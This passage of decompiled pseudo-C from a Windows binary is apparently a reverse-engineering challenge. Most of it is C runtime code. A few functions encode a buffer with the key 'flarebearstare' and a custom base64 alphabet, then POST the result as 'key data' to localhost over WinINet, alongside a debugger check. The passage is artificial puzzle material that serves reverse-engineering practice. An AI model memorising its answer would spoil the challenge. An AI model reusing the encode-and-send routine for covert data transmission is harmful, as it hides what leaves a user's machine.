      sub_403da2(v1 + 12, 4000, 0);
      v2 = v1 + 8;
      (*(int *)v2)++;
    }
    sub_40844e();
  }
  EnterCriticalSection(*(int *)((a1 >> 5) * 4 + (int)&dword_413458) + ((a1 & 0x1f) << 6) + 12);
  return 1;
}


int __cdecl sub_408544(int a1)
{

  return LeaveCriticalSection(*(int *)((a1 >> 5) * 4 + (int)&dword_413458) + ((a1 & 0x1f) << 6) + 12);
}


void __cdecl sub_4086c0(void)
{
  int in_RCX;
  unsigned int v1;
  unsigned int in_RAX;
  unsigned int v2;
  int v3;
  int v4;
  int var_54 [21];
  int local_res0;

  var_54[20] = in_RCX;
  v1 = (unsigned int)&local_res0 - in_RAX & (unsigned int)((unsigned int)&local_res0 < in_RAX) - 1;
  v2 = (int)var_54 + 0x50 & 0xfffff000U;
  while (v1 < v2) {
    v3 = (int)(unsigned int)_alloca(160);
    v2 = v3 + 80;
  }
  v4 = local_res0;
  *(int *)v1 = v4;
  UNRECOVERED(v4);
}


int __cdecl sub_4087f0(void)
{

  return ((uint64_t (*)())sub_4086c0)();
}


int __cdecl sub_4089eb(void)
{

  unk_412cc0 = (int)sub_40a5c8;
  dword_412cbc[0] = (int)sub_409cdc;
  unk_412cc4 = (int)sub_40a659;
  unk_412cc8 = (int)sub_40a6b3;
  unk_412ccc = (int)sub_40a738;
  unk_412cd0 = (int)sub_409cdc;
  unk_412cd4 = (int)sub_409cfd;
  unk_412cd8 = (int)sub_40a671;
  unk_412cdc = (int)sub_40a5d9;
  unk_412ce0 = (int)sub_40a6c4;
  return (int)sub_409cdc;
}


int __cdecl sub_40a77a(void)
{
  int v1;

  v1 = sub_40b5ff(0, 65536, 0x30000);
  if (v1 != 0) {
    // never ran
    sub_401a57();
  }
  return 0;
}


int __cdecl sub_40b5ff(int a1, unsigned int a2, unsigned int a3)
{
  __int64 v1;
  __int64 v2;
  int v3;

  if ((a2 & (a3 & 0xfff7ffffU) & 0xfcf0fce0U) == 0) {
    if (a1 == 0) {
      sub_40c0d9();
    }
    else {
      // never ran
      v1 = sub_40c0d9();
      *(int *)a1 = (int)v1;
    }
    return 0;
  }
  if (a1 != 0) {
    // never ran
    v2 = sub_40c0d9();
    *(int *)a1 = (int)v2;
  }
  v3 = sub_40181c();
  *(int *)v3 = 22;
  sub_401a47();
  return 22;
}

// 0xc0d9 not written: a rounding of the floating point numbers that is computed

// 0xc4e8 is the import IsProcessorFeaturePresent


int __fastcall sub_401000(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = InternetOpenA("Mozilla/5.0 (Windows NT 6.1; WOW64) KEY", 0, 0, 0, 0);
  if (v1 != 0) {
    // never ran
    v2 = InternetConnectA(v1,"localhost", 80, 0, 0, 3, 0, 1);
    if (v2 != 0) {
      v3 = HttpOpenRequestA(v2,"POST",&byte_410e28, 0, 0, 0, 0, 1);
      if (v3 != 0) {
        v4 = HttpSendRequestA(v3, 0, 0, a1, 4);
        if (v4 != 0) {
          InternetCloseHandle(v3);
          InternetCloseHandle(v2);
          InternetCloseHandle(v1);
          return 1;
        }
        sub_40147c("[!] Error sending key data.\n");
        InternetCloseHandle(v3);
        InternetCloseHandle(v2);
        InternetCloseHandle(v1);
        return 0;
      }
      sub_40147c("[!] Could not open internet request.\n");
      return 0;
    }
    sub_40147c("[!] Could not connect to server: %s\n");
    return 0;
  }
  sub_40147c("[!] Could not open internet session.\n");
  return 0;
}


void __fastcall sub_401250(int a1, unsigned int count)
{
  unsigned int v1;

  for (v1 = 0; v1 < count; v1++) {
    // never ran
    *(_BYTE *)(v1 + a1) += *(_BYTE *)(v1 % 14 + (int)"flarebearstare");
  }
  return;
}


int __cdecl sub_4012a0(int a1, unsigned int a2, int a3, unsigned int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  unsigned int v5;
  int v6;
  _BYTE var_4C [68];

  *(_BYTE *)((int)var_4C + 0x40) = 0;
  memcpy((char *)(int)var_4C,"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUV", 48);
  v1 = (int)(a2 % 3);
  memcpy((char *)((int)var_4C + 0x30),"WXYZ0123456789+/", 16);
  if (a2 == 0) {
    // never ran
    v2 = 0;
  }
  else {
    // never ran
    v3 = 1;
    v2 = 0;
    while (v3 - 1 < a2) {
      v4 = (unsigned int)*(_BYTE *)(a1 + v3 - 1) << 16;
      if (a2 > v3) {
        v4 += (unsigned int)*(_BYTE *)(v3 + a1) << 8;
      }
      if (a2 > v3 + 1) {
        v4 += (unsigned int)*(_BYTE *)(v3 + a1 + 1);
      }
      if (a4 <= v2) {
        return 1;
      }
      *(_BYTE *)(a3 + v2) = *(_BYTE *)((int)var_4C + (v4 >> 18 & 0x3f));
      if (a4 <= v2 + 1) {
        return 1;
      }
      *(_BYTE *)(a3 + v2 + 1) = *(_BYTE *)((int)var_4C + (v4 >> 12 & 0x3f));
      v5 = v2 + 2;
      if (a2 > v3) {
        if (a4 <= v5) {
          return 1;
        }
        *(_BYTE *)(a3 + v2 + 2) = *(_BYTE *)((int)var_4C + (v4 >> 6 & 0x3f));
        v5 = v2 + 3;
      }
      if (a2 <= v3 + 1) {
        v2 = v5;
      }
      else {
        if (a4 <= v5) {
          return 1;
        }
        *(_BYTE *)(a3 + v5) = *(_BYTE *)((int)var_4C + (unsigned int)(unsigned __int8)(v4 & 0x3f));
        v2 = v5 + 1;
      }
      v3 += 3;
    }
  }
  v6 = v1 - 1;
  if (v6 == 0 || v6 == 1) {
    // never ran
    do {
      if (a4 <= v2) {
        return 1;
      }
      *(_BYTE *)(a3 + v2) = '=';
      v1++;
      v2++;
    } while (v1 < 3);
  }
  if (a4 <= v2) {
    // never ran
    return 1;
  }
  *(_BYTE *)(a3 + v2) = 0;
  return 0;
}


int __cdecl sub_401427(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  int var_8;

  var_8 = 0;
  v1 = sub_401870(a1, a2,&var_8);
  if (v1 != 0 || var_8 == 0) {
    // never ran
    return v1;
  }
  v2 = sub_40181c();
  if (v2 == 0) {
    // never ran
    return v1;
  }
  v3 = sub_40181c();
  *(int *)v3 = var_8;
  return v1;
}


int __cdecl sub_401467(void)
{

  return dword_4130e0 == (dword_412000 | 1);
}


void __cdecl sub_40167f(int a1)
{

  if (dword_413c90 != 2) {
    // never ran
    sub_40394c();
  }
  sub_4039a9(a1);
  sub_4030a6(255);
  return;
}


int __cdecl sub_4016b0(int a1)
{
  int v1;

  v1 = IsDebuggerPresent();
  dword_41340c = v1;
  sub_403d1c();
  sub_4040cc(a1);
  if (dword_41340c == 0) {
    // never ran
    sub_403d1c();
  }
  return sub_4040b7(-0x3ffffbf7);
}


int __cdecl sub_4017e8(void)
{
  int v1;

  v1 = sub_402ebb();
  if (v1 != 0) {
    // never ran
    return v1 + 12;
  }
  return (int)&byte_412174;
}


int __cdecl sub_4017fb(int a1)
{
  int v1;
  int v2;
  int v3;

  v1 = sub_4017e8();
  *(int *)v1 = a1;
  v2 = sub_40182f(a1);
  v3 = sub_40181c();
  *(int *)v3 = v2;
  return v3;
}


int __cdecl sub_40182f(unsigned int a1)
{
  unsigned int v1;

  for (v1 = 0; v1 < 45; v1++) {
    // never ran
    if (a1 == *(int *)(v1 * 8 + (int)&dword_412008)) {
      return *(int *)(v1 * 8 + (int)&unk_41200c);
    }
  }
  if (a1 < 19 || a1 > 36) {
    // never ran
    return (-(unsigned int)(a1 < 188 || a1 > 202) & 0xe) + 8;
  }
  return 13;
}


int __cdecl sub_401a1c(int a1, int a2, int a3, int a4, int a5)
{
  int v1;

  v1 = DecodePointer(dword_413410);
  if (v1 == 0) {
    // never ran
    sub_401a57();
  }
  return (int)(*(code *)v1)(a1, a2, a3, a4, a5);
}


int __cdecl sub_401a47(void)
{

  return sub_401a1c(0, 0, 0, 0, 0);
}


int __cdecl sub_401a57(void)
{
  int v1;

  v1 = IsProcessorFeaturePresent(23);
  if (v1 != 0) {
    // never ran
    __fastfail(5);
  }
  sub_4018ea();
  return sub_4040b7(-0x3ffffbe9);
}


void __cdecl sub_403055(void)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = dword_412400;
  if (v1 != -1) {
    // never ran
    sub_403d42(v1);
    dword_412400 = -1;
  }
  for (v2 = (int)&dword_412450; v2 < (int)&byte_412570; v2 += 8) {
    // never ran
    v3 = *(int *)v2;
    if (v3 != 0 && *(int *)(v2 + 4) != 1) {
      DeleteCriticalSection(v3);
      sub_404563(v3);
      *(int *)v2 = 0;
    }
  }
  for (v4 = (int)&dword_412450; v4 < (int)&byte_412570; v4 += 8) {
    // never ran
    if (*(int *)v4 != 0 && *(int *)(v4 + 4) == 1) {
      DeleteCriticalSection(*(int *)v4);
    }
  }
  return;
}


void __cdecl sub_4030bc(int a1)
{

  sub_40394c();
  sub_4039a9(a1);
  sub_40317a();
}


int __cdecl sub_4030e7(void)
{

  return sub_403230();
}


int __cdecl sub_40317a(void)
{

  return sub_403230();
}


int __cdecl sub_40394c(void)
{
  int v1;
  int v2;

  v1 = sub_403b73(3);
  if (v1 != 1) {
    // never ran
    v2 = sub_403b73(3);
    if (v2 != 0 || dword_413660 != 1) {
      return v2;
    }
  }
  sub_4039a9(252);
  return sub_4039a9(255);
}


int __cdecl sub_403985(int a1)
{
  unsigned int v1;

  for (v1 = 0; v1 < 23; v1++) {
    // never ran
    if (a1 == *(int *)(v1 * 8 + (int)&dword_40d2a0)) {
      return *(int *)(v1 * 8 + (int)&unk_40d2a4);
    }
  }
  return 0;
}


int __cdecl sub_4039a9(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int length;
  int v6;
  unsigned int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  unsigned int v13;
  int v14;
  int v15;
  _BYTE var_200 [4];
  unsigned __int8 var_1FC [500];

  v1 = sub_403985(a1);
  if (v1 == 0) {
    // never ran
    return v1;
  }
  v2 = sub_403b73(3);
  if (v2 != 1) {
    // never ran
    v3 = sub_403b73(3);
    if (v3 != 0 || dword_413660 != 1) {
      if (a1 == 252) {
        return v3;
      }
      v4 = sub_405d00(&byte_413668, 788,&byte_40dc40);
      if (v4 == 0) {
        word_4138a2 = 0;
        length = GetModuleFileNameW(0,&byte_41369a, 260);
        if (length == 0) {
          v6 = sub_405d00(&byte_41369a, 763,&byte_40dc74);
          if (v6 != 0) {
            goto LABEL_403b5b;
          }
        }
        v7 = sub_405d5c(&byte_41369a);
        if (v7 + 1 >= 61) {
          v8 = sub_405d5c(&byte_41369a);
          v9 = v8 * 2;
          v10 = sub_405d75(v9 + (int)&byte_413624, 763 - (v9 - 118 >> 1),&byte_40dca4, 3);
          if (v10 != 0) {
            goto LABEL_403b5b;
          }
        }
        v11 = sub_405c94(&byte_413668, 788,&byte_40dcac);
        if (v11 == 0) {
          v12 = sub_405c94(&byte_413668, 788, v1);
          if (v12 == 0) {
            v3 = sub_405e33();
            return v3;
          }
        }
      }
LABEL_403b5b:
      sub_401a57();
    }
  }
  v3 = GetStdHandle(-12);
  if (v3 != 0 && v3 != -1) {
    // never ran
    v13 = 0;
    while (v13 < 500) {
      v14 = v1 + (int)v13 * 2;
      var_1FC[v13] = *(_BYTE *)v14;
      if (*(_WORD *)v14 == 0) {
        break;
      }
      v13++;
    }
    var_1FC[499] = 0;
    v15 = sub_405190(var_1FC);
    v3 = WriteFile(v3, var_1FC, v15, var_200, 0);
  }
  return v3;
}


int __cdecl sub_403b73(int a1)
{
  int v1;
  int v2;

  if (a1 >= 0) {
    // never ran
    if (a1 < 3) {
      v1 = dword_413c90;
      dword_413c90 = a1;
      return v1;
    }
    if (a1 == 3) {
      return dword_413c90;
    }
  }
  v2 = sub_40181c();
  *(int *)v2 = 22;
  sub_401a47();
  return -1;
}


void __cdecl sub_403d1c(void)
{

  dword_413f04 = 0;
  return;
}


int __cdecl sub_403d42(int a1)
{
  int v1;

  v1 = dword_413e84 ^ dword_412000;
  if (v1 == 0) {
    // never ran
    return TlsFree(a1);
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v1)(0, 0, a1);
}


int __fastcall sub_403dd0(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  int var_8;

  var_8 = a1;
  v1 = dword_412448;
  if (v1 <= -1) {
    // never ran
    v2 = dword_413ef4 ^ dword_412000;
    var_8 = 0;
    if (v2 == 0) {
      v1 = 0;
    }
    else {
      v3 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))v2)(&var_8, a2,&var_8, 0);
      if (v3 != 122) {
        v1 = 0;
      }
      else {
        v1 = 1;
      }
    }
    dword_412448 = v1;
  }
  return v1 > 0;
}


int __cdecl sub_4040a9(int a1)
{

  return Sleep(a1);
}


int __cdecl sub_4040b7(int a1)
{
  int process;

  process = GetCurrentProcess();
  return TerminateProcess(process, a1);
}


int __cdecl sub_4040cc(int a1)
{

  SetUnhandledExceptionFilter(0);
  return UnhandledExceptionFilter(a1);
}


int __cdecl sub_4040e2(int a1)
{
  int v1;
  int v2;

  v1 = DecodePointer(dword_413c94);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = (int)(*(code *)v1)(a1);
  if (v2 == 0) {
    // never ran
    return 0;
  }
  return 1;
}


int __cdecl sub_40462a(int a1, int a2)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    // never ran
    v2 = sub_406e0c(a1, a2);
    if (v2 != 0 || (a2 == v2 || dword_413df0 == 0)) {
      break;
    }
    sub_4040a9(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_413df0) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


void __cdecl sub_404781(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;

  v1 = *(int *)(a1 + 132);
  if (v1 != 0 && v1 != (int)&dword_412d00) {
    // never ran
    v2 = *(int *)(a1 + 120);
    if (v2 != 0 && *(int *)v2 == 0) {
      v3 = *(int *)(a1 + 128);
      if (v3 != 0 && *(int *)v3 == 0) {
        sub_404563(v3);
        sub_406eb7(*(int *)(a1 + 132));
      }
      v4 = *(int *)(a1 + 124);
      if (v4 != 0 && *(int *)v4 == 0) {
        sub_404563(v4);
        sub_406fb3(*(int *)(a1 + 132));
      }
      sub_404563(*(int *)(a1 + 120));
      sub_404563(*(int *)(a1 + 132));
    }
  }
  v5 = *(int *)(a1 + 136);
  if (v5 != 0 && *(int *)v5 == 0) {
    // never ran
    sub_404563(*(int *)(a1 + 140) - 254);
    sub_404563(*(int *)(a1 + 148) - 128);
    sub_404563(*(int *)(a1 + 152) - 128);
    sub_404563(*(int *)(a1 + 136));
  }
  v6 = *(int *)(a1 + 156);
  if (v6 != (int)&off_412a98 && *(int *)(v6 + 176) == 0) {
    // never ran
    sub_40701a(v6);
    sub_404563(*(int *)(a1 + 156));
  }
  v7 = a1 + 28;
  v8 = a1 + 160;
  for (v9 = 6; v9 != 0; v9--) {
    // never ran
    if (*(int *)(v7 - 8) != (int)&byte_412a94) {
      v10 = *(int *)v7;
      if (v10 != 0 && *(int *)v10 == 0) {
        sub_404563(v10);
        sub_404563(*(int *)v8);
      }
    }
    if (*(int *)(v7 - 12) != 0) {
      v11 = *(int *)(v7 - 4);
      if (v11 != 0 && *(int *)v11 == 0) {
        sub_404563(v11);
      }
    }
    v7 += 16;
    v8 += 4;
  }
  sub_404563(a1);
  return;
}


int __cdecl sub_4048db(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;

  if (a1 == 0) {
    // never ran
    return a1;
  }
  _InterlockedExchangeAdd((int *)a1,-1);
  v1 = *(int *)(a1 + 120);
  if (v1 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v1,-1);
  }
  v2 = *(int *)(a1 + 128);
  if (v2 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v2,-1);
  }
  v3 = *(int *)(a1 + 124);
  if (v3 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v3,-1);
  }
  v4 = *(int *)(a1 + 136);
  if (v4 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v4,-1);
  }
  v5 = a1 + 28;
  for (v6 = 6; v6 != 0; v6--) {
    // never ran
    if (*(int *)(v5 - 8) != (int)&byte_412a94) {
      v7 = *(int *)v5;
      if (v7 != 0) {
        _InterlockedExchangeAdd((int *)v7,-1);
      }
    }
    if (*(int *)(v5 - 12) != 0) {
      v8 = *(int *)(v5 - 4);
      if (v8 != 0) {
        _InterlockedExchangeAdd((int *)v8,-1);
      }
    }
    v5 += 16;
  }
  v9 = *(int *)(a1 + 156);
  _InterlockedExchangeAdd((int *)(v9 + 176),-1);
  return a1;
}


int __cdecl sub_40497b(void)
{
  int v1;
  int v2;
  int v3;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_402ea3();
  if ((*(int *)(v1 + 112) & dword_412cb8) == 0 || *(int *)(v1 + 108) == 0) {
    // never ran
    sub_4043e4(12);
    v2 = sub_4049fb(v1 + 108, dword_412bfc);
    sub_4049f2();
  }
  else {
    // never ran
    v3 = sub_402ea3();
    v2 = *(int *)(v3 + 108);
  }
  if (v2 != 0) {
    // never ran
    return v2;
  }
  sub_4030bc(32);
  return v2;
}


int __cdecl sub_4049f2(void)
{

  return sub_40454e(12);
}


int __cdecl sub_4049fb(int a1, int a2)
{
  int v1;

  if (a2 == 0 || a1 == 0) {
    // never ran
    return 0;
  }
  v1 = *(int *)a1;
  if (v1 != a2) {
    // never ran
    *(int *)a1 = a2;
    sub_4046ec(a2);
    if (v1 != 0) {
      sub_4048db(v1);
      if (*(int *)v1 == 0 && v1 != (int)&byte_412c00) {
        sub_404781(v1);
      }
    }
  }
  return a2;
}


int __cdecl sub_404a64(int a1)
{

  if (a1 == 932) {
    // never ran
    return (int)&byte_40e054;
  }
  if (a1 == 936) {
    // never ran
    return (int)&byte_40e060;
  }
  if (a1 == 949) {
    // never ran
    return (int)&byte_40e06c;
  }
  if (a1 == 950) {
    // never ran
    return (int)&byte_40e078;
  }
  return 0;
}


__int64 __cdecl sub_404b0c(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  unsigned __int8 v5;
  int v6;
  int v7;
  unsigned __int8 v8;

  v1 = a1 + 24;
  sub_404120(v1, 0, 257);
  *(int *)(a1 + 4) = 0;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 540) = 0;
  *(int *)(a1 + 12) = 0;
  *(int *)(a1 + 16) = 0;
  *(int *)(a1 + 20) = 0;
  v2 = (int)&byte_412778 - a1;
  v3 = 0;
  for (v4 = 257; v4 != 0; v4--) {
    // never ran
    v5 = *(_BYTE *)(v2 + v1);
    *(_BYTE *)v1 = v5;
    v1++;
    v3 = (unsigned int)v3 & 0xffffff00U | (unsigned int)v5;
  }
  v6 = a1 + 281;
  for (v7 = 256; v7 != 0; v7--) {
    // never ran
    v8 = *(_BYTE *)(v6 + v2);
    *(_BYTE *)v6 = v8;
    v6++;
    v3 = (unsigned int)v3 & 0xffffff00U | (unsigned int)v8;
  }
  return CONCAT44((unsigned int)v7,(unsigned int)v3);
}


int __cdecl sub_405170(int a1)
{

  return sub_405136(a1, 0);
}


int __cdecl sub_40536a(int a1, int a2, unsigned int a3, int a4, int a5)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned __int16 v2;
  int v3;
  int length;
  int error_code;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  LocalFrame frame;
  _BYTE auStack_res8 [16];

  *(int *)auStack_res8 = a2;
  *(_DWORD *)((int)auStack_res8 + 4) = a3;
  *(int *)((int)auStack_res8 + 8) = a4;
  *(int *)((int)auStack_res8 + 0xc) = a5;
  if (a2 != 0 || a3 == 0) {
    // never ran
    if (a1 != 0) {
      *(int *)a1 = -1;
    }
    if (a3 < 0x80000000U) {
      sub_401ccf(&frame, 0,*(int *)((int)auStack_res8 + 0xc));
      v1 = frame.f_0;
      if (*(int *)(v1 + 168) == 0) {
        v2 = *(_WORD *)((int)auStack_res8 + 8);
        if (v2 < 256) {
          if (a2 != 0) {
            if (a3 == 0) {
              goto LABEL_40547a;
            }
            *(_BYTE *)a2 = (unsigned __int8)v2;
          }
          if (a1 == 0) {
            v3 = 0;
            goto LABEL_4053fd;
          }
          *(int *)a1 = 1;
          v3 = 0;
          goto LABEL_4053fd;
        }
        if (a2 == 0 || a3 == 0) {
          goto LABEL_4053eb;
        }
        sub_404120(a2, 0, a3);
        goto LABEL_4053eb;
      }
      *(int *)auStack_res8 = 0;
      length = WideCharToMultiByte(*(int *)(v1 + 4), 0,(int)auStack_res8 + 8, 1, a2, a3, 0, auStack_res8);
      if (length != 0) {
        if (*(int *)auStack_res8 != 0) {
          goto LABEL_4053eb;
        }
        if (a1 == 0) {
          v3 = 0;
          goto LABEL_4053fd;
        }
        *(int *)a1 = length;
        v3 = 0;
        goto LABEL_4053fd;
      }
      error_code = GetLastError();
      if (error_code != 122) {
        goto LABEL_4053eb;
      }
      if (a2 != 0 && a3 != 0) {
        sub_404120(a2, 0, a3);
      }
LABEL_40547a:
      v6 = sub_40181c();
      *(int *)v6 = 34;
      sub_401a47();
      v3 = 34;
      goto LABEL_4053fd;
LABEL_4053eb:
      v7 = sub_40181c();
      *(int *)v7 = 42;
      v8 = sub_40181c();
      v3 = *(int *)v8;
LABEL_4053fd:
      if (frame.f_c != 0) {
        v9 = frame.f_8 + 112;
        *(int *)v9 &= 0xfffffffdU;
      }
    }
    else {
      v10 = sub_40181c();
      *(int *)v10 = 22;
      sub_401a47();
      v3 = 22;
    }
    return v3;
  }
  if (a1 != 0) {
    // never ran
    *(int *)a1 = 0;
  }
  return 0;
}


int __cdecl sub_40548e(int a1, int a2, int a3, int a4)
{

  return sub_40536a(a1, a2, a3, a4, 0);
}


__int64 __stdcall sub_4054b0(unsigned int a1, unsigned int a2, unsigned int a3, int a4)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  __int64 v8;
  unsigned int v9;

  if (a4 == 0) {
    // never ran
    return CONCAT44(a2 / a3,(unsigned int)(CONCAT44(a2 % a3, a1) / (unsigned __int64)a3));
  }
  v1 = a4;
  v2 = a3;
  v3 = a2;
  v4 = a1;
  while (true) {
    // never ran
    v5 = (int)(v1 >> 1);
    if (v5 == 0) {
      break;
    }
    v2 = v2 >> 1 | v1 << 31;
    v1 = v5;
    v4 = v4 >> 1 | v3 << 31;
    v3 >>= 1;
  }
  v6 = (unsigned int)(((unsigned __int64)(v4 >> 1) | (unsigned __int64)v3 << 31) / (unsigned __int64)(v2 >> 1 | v1 << 31));
  v7 = v6 * (unsigned int)a4;
  v8 = (__int64)a3 * (__int64)v6;
  v9 = (unsigned int)((unsigned __int64)v8 >> 32) + v7;
  if (v9 < v7 || (a2 < v9 || a2 <= v9 && a1 < a3 * v6)) {
    // never ran
    v6--;
  }
  return v6;
}


__int64 __cdecl sub_4056c0(int a1, int a2, int a3, unsigned int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int v6;
  __int64 v7;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = a2;
  while (true) {
    // never ran
    v2 = *(_DWORD *)(a3 + 8);
    v3 = *(_DWORD *)a2;
    v4 = *(_DWORD *)(a3 + 12);
    if (v4 == -2) {
      break;
    }
    if (a4 != -2 && a4 >= v4) {
      return CONCAT44(a4,(unsigned int)a3);
    }
    v5 = ((int)v2 ^ (int)v3) + (int)v4 * 12;
    *(int *)(a3 + 12) = *(int *)(v5 + 16);
    v1 = a4;
    if (*(int *)(v5 + 20) == 0) {
      v6 = v5 + 24;
      sub_407a15(*(int *)v6, a1, 257);
      v7 = sub_407a34(*(int *)v6);
      v1 = (int)((unsigned __int64)v7 >> 32);
    }
  }
  return CONCAT44((unsigned int)v1,(unsigned int)a3);
}


int __cdecl sub_405c94(int a1, int a2, int a3)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  int v4;
  int v5;

  if (a1 != 0 && a2 != 0) {
    // never ran
    if (a3 != 0) {
      for (v1 = a1; a2 != 0 && *(_WORD *)v1 != 0; v1 += 2) {
        a2--;
      }
      if (a2 != 0) {
        v2 = v1 - a3;
        while (a2 != 0) {
          v3 = *(_WORD *)a3;
          *(_WORD *)(v2 + a3) = v3;
          if (v3 == 0) {
            break;
          }
          a3 += 2;
          a2--;
        }
        if (a2 != 0) {
          return 0;
        }
        *(_WORD *)a1 = 0;
        v4 = sub_40181c();
        v5 = 34;
        *(int *)v4 = v5;
        sub_401a47();
        return (unsigned __int8)v5;
      }
    }
    *(_WORD *)a1 = 0;
  }
  v4 = sub_40181c();
  v5 = 22;
  *(int *)v4 = v5;
  sub_401a47();
  return (unsigned __int8)v5;
}


int __cdecl sub_405d00(int a1, int a2, int a3)
{
  int v1;
  unsigned __int16 v2;
  int v3;
  int v4;

  if (a1 != 0 && a2 != 0) {
    // never ran
    if (a3 != 0) {
      v1 = a1 - a3;
      while (a2 != 0) {
        v2 = *(_WORD *)a3;
        *(_WORD *)(v1 + a3) = v2;
        if (v2 == 0) {
          break;
        }
        a3 += 2;
        a2--;
      }
      if (a2 != 0) {
        return 0;
      }
      *(_WORD *)a1 = 0;
      v3 = sub_40181c();
      v4 = 34;
      *(int *)v3 = v4;
      sub_401a47();
      return (unsigned __int8)v4;
    }
    *(_WORD *)a1 = 0;
  }
  v3 = sub_40181c();
  v4 = 22;
  *(int *)v3 = v4;
  sub_401a47();
  return (unsigned __int8)v4;
}


int __cdecl sub_405d5c(int a1)
{
  int v1;

  v1 = a1;
  while (*(_WORD *)v1 != 0) {
    // never ran
    v1 += 2;
  }
  return (v1 + 2 - a1 >> 1) - 1;
}


int __cdecl sub_405d75(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  unsigned __int16 v4;
  int v5;
  unsigned __int16 v6;
  int v7;
  int v8;

  if (a4 != 0) {
    // never ran
    if (a1 == 0) {
      goto LABEL_405db2;
    }
  }
  else {
    // never ran
    if (a1 == 0) {
      if (a2 != a1) {
        goto LABEL_405db2;
      }
      return 0;
    }
  }
  if (a2 != 0) {
    // never ran
    if (a4 == 0) {
      *(_WORD *)a1 = 0;
      return 0;
    }
    if (a3 != 0) {
      if (a4 != -1) {
        v1 = a3 - a1;
        v2 = a1;
        v3 = a2;
        while (true) {
          v4 = *(_WORD *)(v1 + v2);
          *(_WORD *)v2 = v4;
          v2 += 2;
          if (v4 == 0) {
            break;
          }
          v3--;
          if (v3 == 0) {
            goto LABEL_405dfe;
          }
          a4--;
          if (a4 == 0) {
            goto LABEL_405dfe;
          }
        }
LABEL_405dfe:
        if (a4 == 0) {
          *(_WORD *)v2 = 0;
        }
      }
      else {
        v5 = a1 - a3;
        for (v3 = a2; v3 != 0; v3--) {
          v6 = *(_WORD *)a3;
          *(_WORD *)(v5 + a3) = v6;
          if (v6 == 0) {
            break;
          }
          a3 += 2;
        }
      }
      if (v3 != 0) {
        return 0;
      }
      if (a4 != -1) {
        *(_WORD *)a1 = 0;
        v7 = sub_40181c();
        v8 = 34;
        *(int *)v7 = v8;
        sub_401a47();
        return (unsigned __int8)v8;
      }
      *(_WORD *)(a1 + a2 * 2 - 2) = 0;
      return 80;
    }
    *(_WORD *)a1 = 0;
  }
LABEL_405db2:
  v7 = sub_40181c();
  v8 = 22;
  *(int *)v7 = v8;
  sub_401a47();
  return (unsigned __int8)v8;
}


int __cdecl sub_40633d(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int error_code;
  int v6;
  int v7;
  int v8;
  int v9;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && dword_413f08 > (unsigned int)a1) {
      v1 = a1 >> 5;
      v2 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(v2 + *(int *)(v1 * 4 + (int)&dword_413458) + 4) & 1) != 0) {
        sub_4083c9(a1);
        if ((unsigned __int8)(*(_BYTE *)(v2 + *(int *)(v1 * 4 + (int)&dword_413458) + 4) & 1) != 0) {
          v3 = sub_4084dd(a1);
          v4 = FlushFileBuffers(v3);
          if (v4 != 0) {
            error_code = 0;
          }
          else {
            error_code = GetLastError();
          }
          if (error_code == 0) {
            sub_406405(a1);
            return error_code;
          }
          v6 = sub_4017e8();
          *(int *)v6 = error_code;
        }
        v7 = sub_40181c();
        *(int *)v7 = 9;
        error_code = -1;
        sub_406405(a1);
        return error_code;
      }
    }
    v8 = sub_40181c();
    *(int *)v8 = 9;
    sub_401a47();
  }
  else {
    // never ran
    v9 = sub_40181c();
    *(int *)v9 = 9;
  }
  return -1;
}


int __cdecl sub_406405(int a1)
{

  return sub_408544(a1);
}


int __cdecl sub_406e0c(int a1, unsigned int a2)
{
  int v1;
  int v2;
  int v3;
  int error_code;
  int v5;
  int v6;
  int error_code2;
  int v8;
  int v9;

  if (a1 == 0) {
    // never ran
    return sub_406d7a(a2);
  }
  if (a2 != 0) {
    // never ran
    while (a2 < 0xffffffe1U) {
      if (a2 == 0) {
        a2 = 1;
      }
      v1 = HeapReAlloc(dword_413454, 0, a1, a2);
      if (v1 == 0) {
        if (dword_413c98 != 0) {
          v2 = sub_4040e2(a2);
          if (v2 != 0) {
            continue;
          }
          v3 = sub_40181c();
          error_code = GetLastError();
          v5 = sub_40182f(error_code);
          *(int *)v3 = v5;
          v1 = 0;
          return v1;
        }
        v6 = sub_40181c();
        error_code2 = GetLastError();
        v8 = sub_40182f(error_code2);
